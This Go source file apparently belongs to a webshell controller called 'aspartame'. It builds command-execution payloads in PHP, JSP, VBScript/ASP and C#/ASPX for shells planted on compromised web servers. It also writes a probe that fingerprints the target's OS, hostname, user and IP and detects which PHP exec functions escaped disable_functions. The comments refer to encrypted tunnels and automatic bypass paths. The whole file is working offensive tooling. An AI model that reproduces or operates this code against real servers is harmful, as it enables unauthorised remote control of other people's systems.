// Package command 把"一条命令"翻译成目标语言可执行的 payload，
// 对等 Java service/command/CommandService.java 的 buildPayload 部分。
//
// 不负责发送（那是 internal/engine/shell 的事），也不负责编码（encryptor 的事）。
package command

import (
	"strings"

	"aspartame/internal/engine/connection"
	"aspartame/internal/engine/csgen"
	"aspartame/internal/engine/jpsexec"
	"aspartame/internal/model"
)

// BuildOptions 是构建 payload 的可选参数。
type BuildOptions struct {
	// ExecFunc 是 PHP 的命令执行函数（system/exec/shell_exec/passthru/popen/proc_open）。
	// 空则 "system"（与 Java AspartameItem.availableExecFunc 默认值一致）；
	// engine.Exec 会自动填入卡片探活得到的 card.AvailableExecFunc。
	ExecFunc string
	// Dialect 覆盖 ASPX 的 C# 方言（默认 DialectContext，可用 CLI --dialect 切到 Response）。
	Dialect csgen.Dialect
	// DialectSet 表示 Dialect 被显式指定过（零值 DialectResponse 才有意义）。
	DialectSet bool
}

// Payload 把命令翻译成 payload（对等 Java CommandService 的按语言分支）。
func Payload(card *model.Card, command string, opts BuildOptions) string {
	if card == nil {
		return command
	}
	lang := strings.ToUpper(strings.TrimSpace(card.Type))
	isWindows := connection.DetectOS(card) == connection.Windows
	if isWindows {
		command = DetachWindowsGUI(command)
	}
	detached := isWindows && IsWindowsDetached(command)

	switch lang {
	case "PHP":
		return phpPayload(command, opts.ExecFunc)

	case "JSP":
		if jpsexec.IsMode(card.Encryptor) {
			w, d := "0", "0"
			if isWindows {
				w = "1"
			}
			if detached {
				d = "1"
			}
			return jpsexec.Call(jpsexec.OpCmd, command, w, d)
		}
		return jspPayload(command, isWindows, detached)

	case "ASP":
		return aspPayload(command, detached)

	case "ASPX", "ASHX", "ASMX":
		if jpsexec.IsDotNetMode(card.Encryptor) {
			w, d := "0", "0"
			if isWindows {
				w = "1"
			}
			if detached {
				d = "1"
			}
			return jpsexec.CallDotNet(jpsexec.OpCmd, command, w, d)
		}
		return csPayload(card, command, opts)

	default:
		// 未知类型：按 PHP 处理（Java 的 ShellDispatcher default 也是这样）
		return phpPayload(command, opts.ExecFunc)
	}
}

// phpPayload 生成 PHP 命令 payload（白名单外的命令走用户可用的执行函数）。
// 命令统一补 2>&1：原生命令输出什么就返回什么（如命令不存在时的 shell 错误提示）。
func phpPayload(command, execFunc string) string {
	fn := strings.ToLower(strings.TrimSpace(execFunc))
	if fn == "" {
		fn = "system"
	}
	if fn != "none" {
		command += " 2>&1"
	}
	// PHP 单引号字符串里 \\ 与 \' 是仅有的转义：先转义反斜杠再转义单引号，
	// 否则命令自身含 \' 序列（如 shell 的 '\'' 转义）会提前截断 PHP 字符串。
	esc := strings.ReplaceAll(command, `\`, `\\`)
	esc = strings.ReplaceAll(esc, "'", `\'`)
	switch fn {
	case "none":
		// 探活显示全部命令执行函数都被 disable_functions 禁用：给出可读回显，
		// 避免生产 `none('…')` 触发 PHP Fatal error（engine.Exec 会优先走自动绕过路径）。
		return "echo '目标 PHP 已禁用命令执行函数（disable_functions）';"
	case "popen":
		return "$h=popen('" + esc + "', 'r');$r='';while(!feof($h)){$r.=fgets($h);}fclose($h);echo $r;"
	case "proc_open":
		return "$d=Array(Array('pipe','r'),Array('pipe','w'),Array('pipe','w'));$p=proc_open('" + esc + "',$d,$pipes);" +
			"$r=stream_get_contents($pipes[1]);fclose($pipes[0]);fclose($pipes[1]);fclose($pipes[2]);proc_close($p);echo $r;"
	default:
		// shell_exec / system / exec / passthru 都需要 echo 才回显
		return "echo " + fn + "('" + esc + "');"
	}
}

// jspPayload 生成 JSP 命令 payload（Windows 走 cmd /c + GBK 读；Linux 走 /bin/sh -c）。
// stdout/stderr 都回显：原生命令输出什么就返回什么（如命令不存在时 shell 的错误提示）。
func jspPayload(command string, windows, detached bool) string {
	esc := strings.NewReplacer(
		"\\", "\\\\",
		"\"", "\\\"",
		"\r", "\\r",
		"\n", "\\n",
	).Replace(command)

	if windows && detached {
		// start/calc 等不能读 stdout：读流会等到 GUI 进程退出。
		return "try{" +
			"Runtime.getRuntime().exec(new String[]{\"cmd\", \"/c\", \"" + esc + "\"});" +
			"out.print(\"\");" +
			"}catch(Exception e){out.print(e.getMessage());}"
	}
	if windows {
		return "try{" +
			"String[] cmds = new String[]{\"cmd\", \"/c\", \"" + esc + "\"};" +
			"Process p = Runtime.getRuntime().exec(cmds);" +
			"p.getOutputStream().close();" +
			"java.io.BufferedReader br = new java.io.BufferedReader(new java.io.InputStreamReader(p.getInputStream(), \"GBK\"));" +
			"String line; while((line=br.readLine())!=null){out.println(line);};" +
			"java.io.BufferedReader er = new java.io.BufferedReader(new java.io.InputStreamReader(p.getErrorStream(), \"GBK\"));" +
			"while((line=er.readLine())!=null){out.println(line);};" +
			"}catch(Exception e){out.print(e.getMessage());}"
	}
	return "try{" +
		"Process p = Runtime.getRuntime().exec(new String[]{\"/bin/sh\",\"-c\",\"" + esc + "\"});" +
		"p.getOutputStream().close();" +
		"java.io.InputStream is=p.getInputStream();" +
		"int a; while((a=is.read())!=-1) out.print((char)a);" +
		"java.io.InputStream es=p.getErrorStream();" +
		"while((a=es.read())!=-1) out.print((char)a);" +
		"}catch(Exception e){out.print(e);}"
}

// aspPayload 生成 VBScript payload（WScript.Shell Exec，走 cmd /c）。
// detached 为 true 时用非阻塞 Run：GUI/start 进程不能等 StdOut，否则会挂住整个请求。
// stdout/stderr 都回显：原生命令输出什么就返回什么（如命令不存在时 cmd 的错误提示）。
func aspPayload(command string, detached bool) string {
	esc := strings.ReplaceAll(command, "\"", "\"\"")
	if detached {
		return "Set o=CreateObject(\"WScript.Shell\"):" +
			"o.Run \"cmd /c " + esc + "\", 0, False:" +
			"Response.Write \"\""
	}
	// 必须立刻关掉子进程 stdin：终端里执行 cmd 之类的交互命令时，
	// 它会一直等 stdin 而 StdOut.ReadAll 永远不返回（实测卡满 60s 超时，
	// 期间还占着 ECDH 会话锁）。关掉后 cmd 读到 EOF 立即退出。
	return "Set o=CreateObject(\"WScript.Shell\"):" +
		"Set e=o.Exec(\"cmd /c " + esc + "\"):" +
		"e.StdIn.Close:" +
		"Response.Write e.StdOut.ReadAll() & e.StdErr.ReadAll()"
}

// DialectFor 依据卡片选择 C# 方言（关键，别绕过这里）：
//   - ECDH/MAGIC 隧道目标的 shell 模板按 `public static void run(HttpResponse r)`
//     做字符串改写（internal/engine/generator/templates/v2|magic/*.tmpl），必须用 DialectResponse；
//   - 直连（None/编码器）的编译执行型 a.aspx/a.ashx/a.asmx 反射调 Run(HttpContext)，用 DialectContext。
func DialectFor(card *model.Card) csgen.Dialect {
	if card == nil {
		return csgen.DialectContext
	}
	lang := strings.ToUpper(strings.TrimSpace(card.Type))
	if connection.IsTunnel(connection.Resolve(lang, card.Encryptor)) {
		return csgen.DialectResponse
	}
	return csgen.DialectContext
}

// dialectOf 组合 BuildOptions 的显式覆盖与卡片默认。
func dialectOf(card *model.Card, opts BuildOptions) csgen.Dialect {
	if opts.DialectSet {
		return opts.Dialect
	}
	return DialectFor(card)
}

// csPayload 生成 ASPX/ASHX/ASMX 的 C# 源码（白名单命令走纯 .NET API，其余走 cmd.exe）。
func csPayload(card *model.Card, command string, opts BuildOptions) string {
	dialect := dialectOf(card, opts)
	switch strings.ToLower(strings.TrimSpace(command)) {
	case "whoami":
		return csgen.Whoami(dialect)
	case "hostname":
		return csgen.Hostname(dialect)
	case "sysinfo", "systeminfo":
		return csgen.Sysinfo(dialect)
	case "sysinfo-full":
		return csgen.SysinfoFull(dialect)
	case "drives", "wmic logicaldisk get name":
		return csgen.Drives(dialect)
	default:
		escaped := strings.NewReplacer("\r", "", "\n", "").Replace(command)
		return csgen.Exec(dialect, "cmd.exe", "/c "+escaped)
	}
}

// ProbePayload 生成"测试连接"探活 payload（对等 Java ConnectionService.buildTestParams）。
// 输出统一为 ASPARTAME_TEST_OK|os|host|user|ver|addr（字段按语言略有差异）。
func ProbePayload(card *model.Card, opts BuildOptions) string {
	if card == nil {
		return "echo ASPARTAME_TEST_OK"
	}
	switch strings.ToUpper(strings.TrimSpace(card.Type)) {
	case "PHP":
		// 探活不能调用任何可能被 disable_functions 禁用的函数：PHP<8 里
		// function_exists 对被禁函数仍返回 true，而调用它是 Fatal（HTTP 500），
		// 表现为“卡片连接不到”。所以先读黑名单，函数名一律过黑名单再判定。
		return "$__df=','.str_replace(' ','',(string)((function_exists('ini_get'))?@ini_get('disable_functions'):'')).',';" +
			"function __asp_f($n){global $__df;return function_exists($n)&&stripos($__df,','.$n.',')===false;}" +
			// get_current_user() 返回脚本文件属主（常见 root），不是进程有效用户；
			// 优先用 posix_geteuid/posix_getpwuid，取不到再回退。
			"function __asp_u(){if(__asp_f('posix_geteuid')&&__asp_f('posix_getpwuid')){$p=@posix_getpwuid(@posix_geteuid());if(is_array($p)&&isset($p['name']))return $p['name'];}return __asp_f('get_current_user')?@get_current_user():'';}" +
			"echo 'ASPARTAME_TEST_OK|' . " +
			"(__asp_f('php_uname')?@php_uname('s'):'') . '|' . " +
			"(__asp_f('php_uname')?@php_uname('n'):'') . '|' . " +
			"__asp_u() . '|' . " +
			"(__asp_f('phpversion')?@phpversion():'') . '|' . " +
			"(isset($_SERVER['SERVER_ADDR'])?$_SERVER['SERVER_ADDR']:(isset($_SERVER['LOCAL_ADDR'])?$_SERVER['LOCAL_ADDR']:'')) . '|' . " +
			"(__asp_f('shell_exec')?'shell_exec':(__asp_f('system')?'system':(__asp_f('exec')?'exec':(__asp_f('passthru')?'passthru':(__asp_f('popen')?'popen':(__asp_f('proc_open')?'proc_open':'none'))))));"

	case "JSP":
		if jpsexec.IsMode(card.Encryptor) {
			return jpsexec.Call(jpsexec.OpProbe)
		}
		// 必须走 out（JspWriter）而不是 System.out：EVAL 的类壳与 ECDH 模板都从
		// out/toString 捕获响应；System.out 只会写进 Tomcat 控制台。
		return "out.print(\"ASPARTAME_TEST_OK|\" + System.getProperty(\"os.name\") + \"|\" + " +
			"java.net.InetAddress.getLocalHost().getHostName() + \"|\" + System.getProperty(\"user.name\") + \"|\" + " +
			"System.getProperty(\"java.version\") + \"|\" + java.net.InetAddress.getLocalHost().getHostAddress() + \"\\n\");"

	case "ASP":
		return "Set sh=CreateObject(\"WScript.Shell\"):" +
			"Set net=CreateObject(\"WScript.Network\"):" +
			"Response.Write \"ASPARTAME_TEST_OK|Windows|\" & sh.ExpandEnvironmentStrings(\"%COMPUTERNAME%\") & \"|\" & net.UserName & \"|\" & ScriptEngineMajorVersion() & \".\" & ScriptEngineMinorVersion()"

	case "ASPX", "ASHX", "ASMX":
		if jpsexec.IsDotNetMode(card.Encryptor) {
			return jpsexec.CallDotNet(jpsexec.OpProbe)
		}
		return csgen.TestOK(dialectOf(card, opts))

	default:
		return "echo ASPARTAME_TEST_OK"
	}
}
